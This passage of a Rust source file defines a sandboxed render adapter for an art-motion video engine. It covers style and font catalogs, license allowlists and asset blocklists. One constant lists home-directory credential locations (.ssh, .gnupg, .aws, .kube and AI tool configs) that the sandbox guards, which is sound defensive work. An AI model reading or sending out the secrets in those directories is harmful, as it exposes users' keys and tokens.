//! Typed Huashu Art Motion catalogs, asset license allowlist, QA/assembly wrappers, and
//! kernel-sandboxed render adapter.
//!
//! All art recipes, 53 art-history styles, and Canvas explainer grammars are offline-first
//! metadata with dynamic engine hydration. Untrusted workdirs are scanned with
//! `scan_untrusted_source_tree` and executed exclusively via `sandboxed_command` (`bwrap` or
//! `podman` with `--unshare-net` / `--network=none`). Bundled non-MIT demo assets and
//! non-allowlisted commercial fonts are hard-blocked before execution.

use crate::CodeFilmError;
use crate::sandbox::{
    find_in_path, runtime_prefixes_for_binary, sandboxed_command, scan_untrusted_source_tree,
};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::io::Read as _;
use std::path::{Component, Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::time::{Duration, Instant};
use vh_core::ConfinedPath;

pub(crate) const DEFAULT_EXECUTION_TIMEOUT: Duration = Duration::from_secs(120);
pub(crate) const DEFAULT_RENDER_TIMEOUT: Duration = Duration::from_secs(300);
pub(crate) const DEFAULT_QA_TIMEOUT: Duration = Duration::from_secs(90);
pub(crate) const MAX_ASSET_CONTENT_SCAN_BYTES: usize = 2 * 1024 * 1024;
const MAX_PYVENV_CFG_BYTES: usize = 64 * 1024;
const MAX_DEP_SCAN_DEPTH: usize = 32;
const MAX_SPEC_JSON_DEPTH: usize = 64;
const UNRELATED_PROJECT_ROOT_DIRS: &[&str] = &["work", "sandboxes"];
const DEFAULT_STILLS_CSV: &str = "0.5,2.0,4.0";

const SENSITIVE_HOME_DOTDIRS: &[&str] = &[
    ".ssh",
    ".gnupg",
    ".aws",
    ".kube",
    ".config",
    ".claude",
    ".codex",
    ".gemini",
];

const BLOCKED_SOURCE_CONTENT_MARKERS: &[&str] = &[
    "rig_huashu.js",
    "bean_huashu",
    "toon.bean",
    "strokes.js",
    "assets/characters/",
    "clawd-",
    "demos/_shared/hero",
    "demos/long_scroll/frames",
];

const BLOCKED_ASSET_SEGMENTS: &[&str] = &[
    "character_templates",
    "character-templates",
    "avatars",
    "proprietary",
    "non-mit",
    "non_mit",
];

const BLOCKED_ASSET_SUBSTRINGS: &[&str] = &[
    "assets/characters/",
    "character_templates/",
    "character-templates/",
    "demos/_shared/hero",
    "demos/long_scroll/frames",
    "rig_huashu.js",
    "bean_huashu",
    "strokes.js",
    "mascot",
    "avatars/",
    "non-mit",
    "non_mit",
    "proprietary",
];

const BLOCKED_PROPRIETARY_EXTENSIONS: &[&str] = &["psd", "ai", "fla", "aep", "indd", "sketch"];

const FONT_EXTENSIONS: &[&str] = &["ttf", "otf", "woff", "woff2", "ttc", "eot"];

/// Single-component OS system symlinks skipped during ancestor symlink checks.
const OS_SYSTEM_SYMLINK_PREFIXES: &[&str] = &["/home", "/var/run", "/tmp"];

/// Cloud scripts strictly refused unless explicit opt-in is passed.
const BLOCKED_CLOUD_SCRIPTS: &[&str] = &[
    "koubo.py",
    "tts-doubao.mjs",
    "ai-review-video.py",
];

/// Valid typographic weight, style, variant, subset, and variable-axis tokens allowed after an
/// allowlisted open-source font family prefix.
const ALLOWED_FONT_SUFFIX_TOKENS: &[&str] = &[
    "regular",
    "italic",
    "bold",
    "medium",
    "semibold",
    "demibold",
    "light",
    "extralight",
    "ultralight",
    "thin",
    "black",
    "extrabold",
    "heavy",
    "book",
    "normal",
    "variable",
    "variablefont",
    "vf",
    "display",
    "text",
    "mono",
    "sans",
    "serif",
    "slab",
    "condensed",
    "expanded",
    "narrow",
    "wide",
    "roman",
    "oblique",
    "latin",
    "latinext",
    "cyrillic",
    "greek",
    "opsz",
    "wght",
    "slnt",
    "ital",
    "wdth",
    "ui",
    "nf",
    "nerd",
    "pro",
    "alt",
    "tc",
    "sc",
    "jp",
    "kr",
    "semibolditalic",
    "demibolditalic",
    "bolditalic",
    "mediumitalic",
    "lightitalic",
    "extralightitalic",
    "ultralightitalic",
    "extrabolditalic",
    "thinitalic",
    "blackitalic",
    "heavyitalic",
    "bookitalic",
    "regularitalic",
];

/// Open-source SIL OFL / Apache-2.0 / MIT font family stems explicitly allowlisted for Huashu renders.
const ALLOWED_OPEN_FONT_STEMS: &[&str] = &[
    "inter",
    "intertight",
    "onest",
    "jetbrainsmono",
    "jetbrains-mono",
    "ibmplex",
    "ibm-plex",
    "ibmplexsans",
    "ibmplexmono",
    "ibmplexserif",
    "spacegrotesk",
    "space-grotesk",
    "notosans",
    "noto-sans",
    "notoserif",
    "noto-serif",
    "plusjakartasans",
    "plus-jakarta-sans",
    "sourcecodepro",
    "source-code-pro",
    "sourcesans",
    "source-sans",
    "dmsans",
    "dm-sans",
    "roboto",
    "robotomono",
    "robotoslab",
    "fira",
    "firacode",
    "firasans",
    "firamono",
    "geist",
    "geistmono",
    "geistsans",
    "instrument",
    "instrumentsans",
    "instrumentserif",
    "manrope",
    "worksans",
    "work-sans",
    "lato",
    "opensans",
    "open-sans",
    "outfit",
    "sora",
    "lexend",
    "publicsans",
    "public-sans",
    "atkinson",
];

/// Structured output returned by Huashu Best One, Nuwa, and Darwin command executions.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HuashuCommandOutput {
    pub ok: bool,
    pub exit_code: i32,
    pub stdout: String,
    pub stderr: String,
    pub parsed_json: Option<serde_json::Value>,
    pub command_label: String,
}

/// High-level visual family for Huashu art motion recipes.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum HuashuArtFamily {
    PainterlyFineArt,
    GraphicModernist,
    DigitalRetro,
}

impl HuashuArtFamily {
    /// Returns the canonical kebab-case identifier for this art family.
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::PainterlyFineArt => "painterly-fine-art",
            Self::GraphicModernist => "graphic-modernist",
            Self::DigitalRetro => "digital-retro",
        }
    }
}

/// Static catalog descriptor for a Huashu art motion rendering recipe.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
pub struct HuashuArtRecipe {
    pub id: &'static str,
    pub name: &'static str,
    pub family: HuashuArtFamily,
    pub palette_hint: &'static str,
    pub motion_signature: &'static str,
    pub best_for: &'static str,
    pub mit_safe: bool,
}

/// Static catalog of 12 curated MIT-safe Huashu art motion recipes across all 3 visual families.
pub const HUASHU_ART_RECIPES: &[HuashuArtRecipe] = &[
    HuashuArtRecipe {
        id: "01_ink_wash",
        name: "Ink Wash",
        family: HuashuArtFamily::PainterlyFineArt,
        palette_hint: "Warm rice paper, sumi charcoal, muted vermilion seal accent",
        motion_signature: "Slow capillary ink blooms with unhurried brush reveal wipes",
        best_for: "Reflective essays, historical chapters, calm conceptual intros",
        mit_safe: true,
    },
    HuashuArtRecipe {
        id: "02_oil_impasto",
        name: "Oil Impasto",
        family: HuashuArtFamily::PainterlyFineArt,
        palette_hint: "Ochre, ultramarine shadow, titanium cream highlights",
        motion_signature: "Tactile palette-knife stroke builds with gentle parallax drift",
        best_for: "Storytelling openers, biographical sequences, rich visual metaphors",
        mit_safe: true,
    },
    HuashuArtRecipe {
        id: "03_watercolor_wash",
        name: "Watercolor Wash",
        family: HuashuArtFamily::PainterlyFineArt,
        palette_hint: "Soft cerulean, sage wash, warm parchment paper grain",
        motion_signature: "Layered wet-edge washes fading in with delicate line ink overlays",
        best_for: "Educational narratives, nature explainers, approachable tutorials",
        mit_safe: true,
    },
    HuashuArtRecipe {
        id: "04_ukiyo_woodblock",
        name: "Ukiyo Woodblock",
        family: HuashuArtFamily::PainterlyFineArt,
        palette_hint: "Prussian indigo, warm cedar, muted coral, crisp keyblock ink",
        motion_signature: "Stepped print-register reveals with crisp carved outline motion",
        best_for: "Chapter cards, craft process stories, stylized landscape transitions",
        mit_safe: true,
    },
    HuashuArtRecipe {
        id: "05_bauhaus_grid",
        name: "Bauhaus Grid",
        family: HuashuArtFamily::GraphicModernist,
        palette_hint: "Off-white drafting stock, matte black, primary crimson and cobalt accents",
        motion_signature: "Geometric snap slides along modular ruler guides with crisp easing",
        best_for: "Design systems, structural comparisons, architectural breakdowns",
        mit_safe: true,
    },
    HuashuArtRecipe {
        id: "06_swiss_editorial",
        name: "Swiss Editorial",
        family: HuashuArtFamily::GraphicModernist,
        palette_hint: "Porcelain ground, hairline slate rules, high-contrast graphite type",
        motion_signature: "Disciplined baseline reveals, tight typographic tracking, zero clutter",
        best_for: "Data journalism, analytical essays, executive product narratives",
        mit_safe: true,
    },
    HuashuArtRecipe {
        id: "07_risograph_print",
        name: "Risograph Print",
        family: HuashuArtFamily::GraphicModernist,
        palette_hint: "Halftone teal, fluorescent coral, warm newsprint overprint",
        motion_signature: "Two-tone plate registration shifts at 12fps tactile print cadence",
        best_for: "Indie launches, creator essays, energetic visual summaries",
        mit_safe: true,
    },
    HuashuArtRecipe {
        id: "08_papercut_collage",
        name: "Papercut Collage",
        family: HuashuArtFamily::GraphicModernist,
        palette_hint: "Layered matte cardstock tones with soft ambient contact shadows",
        motion_signature: "Depth-staged paper slices sliding into frame with subtle tilt",
        best_for: "Multi-layer system diagrams, playful explainers, tactile storyboards",
        mit_safe: true,
    },
    HuashuArtRecipe {
        id: "09_postimp",
        name: "Post-Impressionist Brush",
        family: HuashuArtFamily::PainterlyFineArt,
        palette_hint: "Luminous cobalt night, amber directional dashes, expressive warm highlights",
        motion_signature: "Directional short-stroke flow fields sweeping across focal contours",
        best_for: "Emotional climax visuals, artistic title sequences, evocative transitions",
        mit_safe: true,
    },
    HuashuArtRecipe {
        id: "10_pixel_crt",
        name: "Pixel CRT",
        family: HuashuArtFamily::DigitalRetro,
        palette_hint: "Phosphor amber and emerald on deep charcoal scanline raster",
        motion_signature: "Quantized pixel steps, crisp sprite swaps, subtle horizontal scan",
        best_for: "Retro computing history, game dev breakdowns, nostalgic chapter bumpers",
        mit_safe: true,
    },
    HuashuArtRecipe {
        id: "11_cyber_terminal",
        name: "Cyber Terminal",
        family: HuashuArtFamily::DigitalRetro,
        palette_hint: "Pure obsidian canvas, monospace ice-white, disciplined electric blue cursor",
        motion_signature: "Typed command streams, deterministic log ticks, crisp pane focus shifts",
        best_for: "Developer tooling demos, security walkthroughs, CLI architecture explainers",
        mit_safe: true,
    },
    HuashuArtRecipe {
        id: "12_vapor_synth",
        name: "Vapor Synth",
        family: HuashuArtFamily::DigitalRetro,
        palette_hint: "Deep twilight violet, magenta horizon gradient, crisp cyan wireframe grid",
        motion_signature: "Smooth perspective grid dolly with rhythmic synth-pulse highlights",
        best_for: "Music-driven hooks, futurism segments, stylized retro-tech intros",
        mit_safe: true,
    },
];

/// Owned descriptor for a discovered or cataloged Huashu Art Motion style (`01_cave`..`55_dunhuang`).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct HuashuStyleEntry {
    pub id: String,
    pub name: String,
    pub layer: String,
    pub family: HuashuArtFamily,
    pub recipe_path: Option<PathBuf>,
    pub scene_path: Option<PathBuf>,
    pub has_scene_impl: bool,
    pub mit_safe: bool,
}

/// Complete 53-style fallback catalog mirroring `references/style-recipes/` (`01`..`55`).
const FALLBACK_ART_STYLES: &[(&str, &str, &str, HuashuArtFamily)] = &[
    ("01_cave", "Cave Painting", "period-specimen", HuashuArtFamily::PainterlyFineArt),
    ("02_egypt", "Egyptian Tomb Painting", "period-specimen", HuashuArtFamily::GraphicModernist),
    ("03_greek", "Attic Black-Figure", "period-specimen", HuashuArtFamily::GraphicModernist),
    ("04_roman", "Pompeii Mosaic", "material-layer", HuashuArtFamily::GraphicModernist),
    ("05_gothic", "Gothic Illuminated Manuscript", "period-specimen", HuashuArtFamily::PainterlyFineArt),
    ("06_renaissance", "Renaissance Sfumato", "period-specimen", HuashuArtFamily::PainterlyFineArt),
    ("08_impressionism", "Impressionism", "material-layer", HuashuArtFamily::PainterlyFineArt),
    ("09_postimp", "Van Gogh Post-Impressionism", "material-layer", HuashuArtFamily::PainterlyFineArt),
    ("10_nouveau", "Mucha Art Nouveau", "period-specimen", HuashuArtFamily::GraphicModernist),
    ("11_cubism", "Analytical Cubism", "material-layer", HuashuArtFamily::GraphicModernist),
    ("12_bauhaus", "Bauhaus", "material-layer", HuashuArtFamily::GraphicModernist),
    ("13_pop", "Lichtenstein Pop Art", "material-layer", HuashuArtFamily::GraphicModernist),
    ("14_8bit", "8-bit Pixel", "material-layer", HuashuArtFamily::DigitalRetro),
    ("15_raytrace", "Early Raytraced CGI", "material-layer", HuashuArtFamily::DigitalRetro),
    ("16_2026", "Contemporary Flat Illustration", "material-layer", HuashuArtFamily::GraphicModernist),
    ("17_ink", "Chinese Freehand Ink", "material-layer", HuashuArtFamily::PainterlyFineArt),
    ("18_klimt", "Klimt Golden Period", "period-specimen", HuashuArtFamily::PainterlyFineArt),
    ("19_munch", "Munch Expressionism", "period-specimen", HuashuArtFamily::PainterlyFineArt),
    ("20_dunhuang", "Dunhuang Murals", "period-specimen", HuashuArtFamily::PainterlyFineArt),
    ("21_kusama", "Kusama Polka Dots", "period-specimen", HuashuArtFamily::GraphicModernist),
    ("22_constructivism", "Russian Constructivism", "material-layer", HuashuArtFamily::GraphicModernist),
    ("23_dali", "Dali Surrealism", "period-specimen", HuashuArtFamily::PainterlyFineArt),
    ("24_hopper", "Hopper American Realism", "period-specimen", HuashuArtFamily::PainterlyFineArt),
    ("25_ghibli", "Ghibli Watercolor", "material-layer", HuashuArtFamily::PainterlyFineArt),
    ("26_vaporwave", "Vaporwave / Cyber Neon", "material-layer", HuashuArtFamily::DigitalRetro),
    ("27_kirby", "Marvel Kirby Cosmic Era", "period-specimen", HuashuArtFamily::GraphicModernist),
    ("28_monet", "Monet Water Lilies", "period-specimen", HuashuArtFamily::PainterlyFineArt),
    ("29_seurat", "Seurat Pointillism", "material-layer", HuashuArtFamily::PainterlyFineArt),
    ("30_matisse", "Matisse Cutouts", "material-layer", HuashuArtFamily::GraphicModernist),
    ("31_haring", "Keith Haring", "period-specimen", HuashuArtFamily::GraphicModernist),
    ("32_rembrandt", "Rembrandt Chiaroscuro", "material-layer", HuashuArtFamily::PainterlyFineArt),
    ("33_rubberhose", "1930s Rubber-Hose Cartoon", "period-specimen", HuashuArtFamily::GraphicModernist),
    ("34_shadowpuppet", "Chinese Shadow Puppetry", "period-specimen", HuashuArtFamily::GraphicModernist),
    ("35_shinkai", "Makoto Shinkai Light", "material-layer", HuashuArtFamily::DigitalRetro),
    ("36_picasso_blue", "Picasso Blue Period", "period-specimen", HuashuArtFamily::PainterlyFineArt),
    ("37_rick_morty", "Rick and Morty Vector", "period-specimen", HuashuArtFamily::DigitalRetro),
    ("38_giotto", "Giotto Mass and Narrative", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("39_piero", "Piero della Francesca Geometric Order", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("40_raphael", "Raphael Harmonious Composition", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("41_michelangelo", "Michelangelo Sculptural Mass", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("42_guardi", "Guardi Broken Light", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("43_lorenzetti", "Ambrogio Lorenzetti Social Space", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("44_cortona", "Pietro da Cortona Baroque Mass", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("45_renoir", "Renoir Warm-Cool Interplay", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("46_pissarro", "Pissarro Living Flow", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("47_sisley", "Sisley Air and Weather", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("48_gauguin", "Gauguin Flat Planes and Symbolic Color", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("49_chagall", "Chagall Memory Space", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("50_ma_yuan", "Ma Yuan Off-Center Ink", "research-recipe", HuashuArtFamily::PainterlyFineArt),
    ("51_persian_miniature", "Persian Miniature", "research-recipe", HuashuArtFamily::GraphicModernist),
    ("52_south_park", "South Park Digital Cutout", "research-recipe", HuashuArtFamily::DigitalRetro),
    ("53_pixar", "Pixar Form and Materiality", "research-recipe", HuashuArtFamily::DigitalRetro),
    ("55_dunhuang", "Dunhuang Northern Dynasties Murals", "research-recipe", HuashuArtFamily::PainterlyFineArt),
];

/// Static catalog descriptor for a Huashu explainer motion grammar.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
pub struct HuashuExplainerGrammar {
    pub id: &'static str,
    pub name: &'static str,
    pub visual_archetype: &'static str,
    pub pacing_notes: &'static str,
    pub best_for: &'static str,
}

/// All 9 supported Huashu explainer visual grammars (backward-compatible legacy catalog).
pub const HUASHU_EXPLAINER_GRAMMARS: &[HuashuExplainerGrammar] = &[
    HuashuExplainerGrammar {
        id: "kurzgesagt",
        name: "Kurzgesagt",
        visual_archetype: "Bold flat vector geometry, luminous scale zooms, crisp icon metaphors",
        pacing_notes: "Steady 2 to 4 second visual beats with smooth continuous camera scale shifts",
        best_for: "Science explainers, macro systems thinking, big-picture narratives",
    },
    HuashuExplainerGrammar {
        id: "vox",
        name: "Vox",
        visual_archetype: "Editorial paper textures, highlighted archival clippings, clean callout arrows",
        pacing_notes: "Conversational journalism cadence with decisive highlight wipes on key quotes",
        best_for: "Deep-dive essays, policy or industry breakdowns, sourced commentary",
    },
    HuashuExplainerGrammar {
        id: "three-blue-one-brown",
        name: "3Blue1Brown",
        visual_archetype: "Dark slate mathematical plane, smooth morphing curves, color-coded equations",
        pacing_notes: "Deliberate visual proofs where every transformation stays legible before advancing",
        best_for: "Math intuition, algorithms, neural networks, geometric reasoning",
    },
    HuashuExplainerGrammar {
        id: "whiteboard",
        name: "Whiteboard",
        visual_archetype: "Clean light board with progressive hand-drawn ink paths and minimal spot color",
        pacing_notes: "Additive sketch buildup synced directly to spoken phrase structure",
        best_for: "Tutorials, mental models, workshop lessons, step-by-step frameworks",
    },
    HuashuExplainerGrammar {
        id: "kinetic-type",
        name: "Kinetic Type",
        visual_archetype: "High-contrast typographic lockups, scale shifts, disciplined grid anchors",
        pacing_notes: "Tight rhythmic word reveals synchronized to vocal cadence and hooks",
        best_for: "Video openers, manifesto statements, quote callouts, punchy shorts",
    },
    HuashuExplainerGrammar {
        id: "keynote-ui",
        name: "Keynote UI",
        visual_archetype: "Floating product cards, spotlighted interface mockups, calm depth staging",
        pacing_notes: "Clean Magic-Move transitions with generous dwell time on active UI controls",
        best_for: "SaaS launches, feature walkthroughs, developer product announcements",
    },
    HuashuExplainerGrammar {
        id: "finance-chart",
        name: "Finance Chart",
        visual_archetype: "Precision line and bar series, tabular figures, delta badges, source footers",
        pacing_notes: "Measured axis reveals followed by focused callouts on inflection points",
        best_for: "Market analysis, revenue proofs, benchmark comparisons, KPI recaps",
    },
    HuashuExplainerGrammar {
        id: "documentary-timeline",
        name: "Documentary Timeline",
        visual_archetype: "Horizontal chronological rail, dated milestone nodes, archival photo frames",
        pacing_notes: "Smooth horizontal scrub between eras with brief pauses on pivotal years",
        best_for: "Tech history, company retrospectives, investigative chronologies",
    },
    HuashuExplainerGrammar {
        id: "procedural-diagram",
        name: "Procedural Diagram",
        visual_archetype: "Node-and-edge state graphs, animated packet flows, highlighted active paths",
        pacing_notes: "Sequential step illumination showing inputs, transforms, and outputs clearly",
        best_for: "Software architecture, pipelines, security models, distributed workflows",
    },
];

/// Descriptor for one of the 8 real Huashu Art Motion Canvas explainer grammars in `scripts/engine/clips/`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct HuashuCanvasGrammar {
    pub id: String,
    pub name: String,
    pub category: String,
    pub script_rel: String,
    pub summary: String,
    pub best_for: String,
}

const CANVAS_GRAMMAR_SPECS: &[(&str, &str, &str, &str, &str, &str)] = &[
    (
        "t1_3b1b",
        "3Blue1Brown / Manim",
        "technical",
        "scripts/engine/clips/t1_3b1b.js",
        "Pure black stage with Write stroke reveals and TransformMatchingTex equation morphing.",
        "Math proofs, algorithms, neural networks, geometric intuition",
    ),
    (
        "t2_keynote_ui",
        "Keynote UI",
        "technical",
        "scripts/engine/clips/t2_keynote_ui.js",
        "Single-focus product stage with screenshot hero zoom, smooth or snap camera cues, and step cards.",
        "Tutorials, SaaS feature walkthroughs, product metrics",
    ),
    (
        "t3_finance_chart",
        "Finance Chart",
        "technical",
        "scripts/engine/clips/t3_finance_chart.js",
        "Data-driven bar, line, and candlestick charts with header, axes, source citation, and callouts.",
        "Market analysis, revenue proofs, KPI comparisons",
    ),
    (
        "y1_kurzgesagt",
        "Kurzgesagt",
        "youtube",
        "scripts/engine/clips/y1_kurzgesagt.js",
        "Flat dark charcoal science stage with satellite nodes, signal pulses, and logarithmic scale travel.",
        "Science explainers, macro systems thinking, conceptual deep dives",
    ),
    (
        "y2_vox",
        "Vox Collage",
        "youtube",
        "scripts/engine/clips/y2_vox.js",
        "60fps smooth camera chase over a tabletop collage linked by red string with 12fps halftone and highlighter beats.",
        "Editorial essays, journalism breakdowns, annotated evidence",
    ),
    (
        "y3_whiteboard",
        "Whiteboard Sketch",
        "youtube",
        "scripts/engine/clips/y3_whiteboard.js",
        "RSA-style progressive marker handwriting, hand-drawn icons, connecting arrows, and full-board pull-out.",
        "Mental models, tutorials, workshop lessons, frameworks",
    ),
    (
        "y4_storytime",
        "Storytime Character",
        "youtube",
        "scripts/engine/clips/y4_storytime.js",
        "Snappy 0.1s pose cuts and reaction punch-ins driven by an authorized character frame library.",
        "Narrative commentary, character reaction inserts, comedic beats",
    ),
    (
        "y5_kinetic_type",
        "Kinetic Typography",
        "youtube",
        "scripts/engine/clips/y5_kinetic_type.js",
        "Type-as-actor stage with spring-overshoot headline slams, rolling stat pages, and color-band wipes.",
        "Openers, manifesto statements, quote callouts, punchy shorts",
    ),
];

/// Options for rendering preview stills via `scripts/engine/render.py --stills`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HuashuRenderStillsOptions {
    pub stills_csv: String,
    pub fps: Option<u32>,
    pub width: Option<u32>,
    pub height: Option<u32>,
    pub solo: Option<String>,
    pub film: Option<String>,
    pub no_counter: bool,
}

impl Default for HuashuRenderStillsOptions {
    fn default() -> Self {
        Self {
            stills_csv: DEFAULT_STILLS_CSV.to_owned(),
            fps: None,
            width: None,
            height: None,
            solo: None,
            film: None,
            no_counter: false,
        }
    }
}

/// Options for rendering a full video or parametric clip via `scripts/engine/render.py`.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct HuashuRenderSpecOptions {
    pub alpha: bool,
    pub fps: Option<u32>,
    pub width: Option<u32>,
    pub height: Option<u32>,
    pub audio_rel: Option<PathBuf>,
    pub crf: Option<u32>,
    pub from_sec: Option<f64>,
    pub to_sec: Option<f64>,
    pub film: Option<String>,
    pub solo: Option<String>,
}

/// Health report for the local Huashu Art Motion runtime and kernel sandbox availability.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HuashuDoctorReport {
    pub engine_root: PathBuf,
    pub engine_present: bool,
    pub venv_python: PathBuf,
    pub venv_present: bool,
    pub chromium_cache_present: bool,
    pub sandbox_runtime_available: bool,
    pub ready: bool,
    pub notes: Vec<String>,
}

/// Offline-first, kernel-sandboxed adapter for Huashu Art Motion styles, Canvas grammars,
/// rendering (`scripts/engine/render.py`), and all 8 QA/assembly scripts.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HuashuAdapter {
    pub engine_root: PathBuf,
    pub venv_dir: PathBuf,
    pub chromium_cache_dir: PathBuf,
}

impl Default for HuashuAdapter {
    fn default() -> Self {
        Self {
            engine_root: resolve_data_subpath("engines/huashu-art-motion"),
            venv_dir: resolve_data_subpath("venvs/huashu-suite"),
            chromium_cache_dir: resolve_playwright_browsers_path(),
        }
    }
}

impl HuashuAdapter {
    /// Creates a `HuashuAdapter` with explicit local paths for engine, venv, and browser cache.
    pub fn with_paths(
        engine_root: PathBuf,
        venv_dir: PathBuf,
        chromium_cache_dir: PathBuf,
    ) -> Self {
        Self {
            engine_root,
            venv_dir,
            chromium_cache_dir,
        }
    }

    /// Inspects local readiness of the Huashu engine tree (`scripts/engine/render.py`),
    /// unified Python venv, `Playwright` `Chromium` cache, and `bwrap` or `podman` kernel sandbox.
    pub fn doctor(&self) -> HuashuDoctorReport {
        let render_script = self.render_script_path();
        let engine_present = self.engine_root.is_dir() && render_script.is_file();
        let resolved_py = resolve_venv_python(&self.venv_dir)
            .filter(|path| vh_core::proc::executable_file(path));
        let venv_present = resolved_py.is_some();
        let venv_python = resolved_py.unwrap_or_else(|| self.venv_dir.join("bin").join("python"));
        let chromium_cache_present = populated_dir(&self.chromium_cache_dir);
        let sandbox_runtime_available = Path::new("/usr/bin/bwrap").is_file()
            || find_in_path("bwrap").is_some()
            || Path::new("/usr/bin/podman").is_file()
            || find_in_path("podman").is_some();

        let ready =
            engine_present && venv_present && chromium_cache_present && sandbox_runtime_available;

        let mut notes = Vec::new();
        if !self.engine_root.is_dir() {
            notes.push(format!(
                "Huashu engine directory missing at {}",
                self.engine_root.display()
            ));
        } else if !render_script.is_file() {
            notes.push(format!(
                "Huashu render entrypoint missing at {}",
                render_script.display()
            ));
        }
        if !venv_present {
            notes.push(format!(
                "Huashu Python venv missing at {}",
                venv_python.display()
            ));
        }
        if !chromium_cache_present {
            notes.push(format!(
                "Playwright Chromium cache directory missing at {}",
                self.chromium_cache_dir.display()
            ));
        }
        if !sandbox_runtime_available {
            notes.push(
                "Neither bwrap nor podman is available; Huashu execution is fail-closed."
                    .to_owned(),
            );
        }
        if ready {
            let styles_count = self.list_styles(None).len();
            notes.push(format!(
                "Huashu Art Motion runtime ({styles_count} styles, 8 Canvas grammars), Playwright cache, and kernel sandbox are ready."
            ));
        }

        HuashuDoctorReport {
            engine_root: self.engine_root.clone(),
            engine_present,
            venv_python,
            venv_present,
            chromium_cache_present,
            sandbox_runtime_available,
            ready,
            notes,
        }
    }

    /// Lists static Huashu art recipes (12 curated entries), optionally filtered by substring match.
    pub fn list_recipes(&self, filter: Option<&str>) -> Vec<&'static HuashuArtRecipe> {
        let needle = filter
            .map(|raw| raw.trim().to_ascii_lowercase())
            .filter(|s| !s.is_empty());

        HUASHU_ART_RECIPES
            .iter()
            .filter(|recipe| match needle.as_deref() {
                None => true,
                Some(q) => {
                    recipe.id.to_ascii_lowercase().contains(q)
                        || recipe.name.to_ascii_lowercase().contains(q)
                        || recipe.family.as_str().to_ascii_lowercase().contains(q)
                        || recipe.best_for.to_ascii_lowercase().contains(q)
                }
            })
            .collect()
    }

    /// Lists static Huashu explainer grammars (9 legacy entries), optionally filtered by substring.
    pub fn list_grammars(&self, filter: Option<&str>) -> Vec<&'static HuashuExplainerGrammar> {
        let needle = filter
            .map(|raw| raw.trim().to_ascii_lowercase())
            .filter(|s| !s.is_empty());

        HUASHU_EXPLAINER_GRAMMARS
            .iter()
            .filter(|grammar| match needle.as_deref() {
                None => true,
                Some(q) => {
                    grammar.id.to_ascii_lowercase().contains(q)
                        || grammar.name.to_ascii_lowercase().contains(q)
                        || grammar.visual_archetype.to_ascii_lowercase().contains(q)
                        || grammar.best_for.to_ascii_lowercase().contains(q)
                }
            })
            .collect()
    }

    /// Dynamically discovers and hydrates all 53 art-history styles (`01_cave`..`55_dunhuang`)
    /// from `<engine_root>/references/style-recipes/*.md` and
    /// `<engine_root>/scripts/engine/scenes/*.js`, falling back cleanly to the built-in 53-style
    /// catalog when the engine directory is not present on disk.
    pub fn list_styles(&self, filter: Option<&str>) -> Vec<HuashuStyleEntry> {
        let recipes_dir = self.engine_root.join("references").join("style-recipes");
        let scenes_dir = self.engine_root.join("scripts").join("engine").join("scenes");

        let mut map: BTreeMap<String, HuashuStyleEntry> = BTreeMap::new();
        for &(id, name, layer, family) in FALLBACK_ART_STYLES {
            let candidate_recipe = recipes_dir.join(format!("{id}.md"));
            let candidate_scene = scenes_dir.join(format!("{id}.js"));
            let recipe_path = candidate_recipe.is_file().then_some(candidate_recipe);
            let scene_path = candidate_scene.is_file().then_some(candidate_scene);
            let has_scene_impl = scene_path.is_some();
            map.insert(
                id.to_owned(),
                HuashuStyleEntry {
                    id: id.to_owned(),
                    name: name.to_owned(),
                    layer: layer.to_owned(),
                    family,
                    recipe_path,
                    scene_path,
                    has_scene_impl,
                    mit_safe: true,
                },
            );
        }

        if recipes_dir.is_dir()
            && let Ok(entries) = std::fs::read_dir(&recipes_dir)
        {
            for entry in entries.flatten() {
                let path = entry.path();
                if path.extension().and_then(std::ffi::OsStr::to_str) != Some("md") {
                    continue;
                }
                let Some(stem) = path.file_stem().and_then(std::ffi::OsStr::to_str) else {
                    continue;
                };
                if !is_numbered_style_id(stem) {
                    continue;
                }
                let scene_candidate = scenes_dir.join(format!("{stem}.js"));
                let scene_path = scene_candidate.is_file().then_some(scene_candidate);
                let has_scene_impl = scene_path.is_some();
                let heading_name = extract_markdown_heading(&path);
                if let Some(existing) = map.get_mut(stem) {
                    existing.recipe_path = Some(path);
                    existing.scene_path = scene_path;
                    existing.has_scene_impl = has_scene_impl;
                    if let Some(title) = heading_name
                        && !title.is_empty()
                    {
                        existing.name = title;
                    }
                } else {
                    map.insert(
                        stem.to_owned(),
                        HuashuStyleEntry {
                            id: stem.to_owned(),
                            name: heading_name.unwrap_or_else(|| title_from_style_id(stem)),
                            layer: "discovered".to_owned(),
                            family: HuashuArtFamily::PainterlyFineArt,
                            recipe_path: Some(path),
                            scene_path,
                            has_scene_impl,
                            mit_safe: true,
                        },
                    );
                }
            }
        }

        let needle = filter
            .map(|raw| raw.trim().to_ascii_lowercase())
            .filter(|s| !s.is_empty());

        map.into_values()
            .filter(|entry| match needle.as_deref() {
                None => true,
                Some(q) => {
                    entry.id.to_ascii_lowercase().contains(q)
                        || entry.name.to_ascii_lowercase().contains(q)
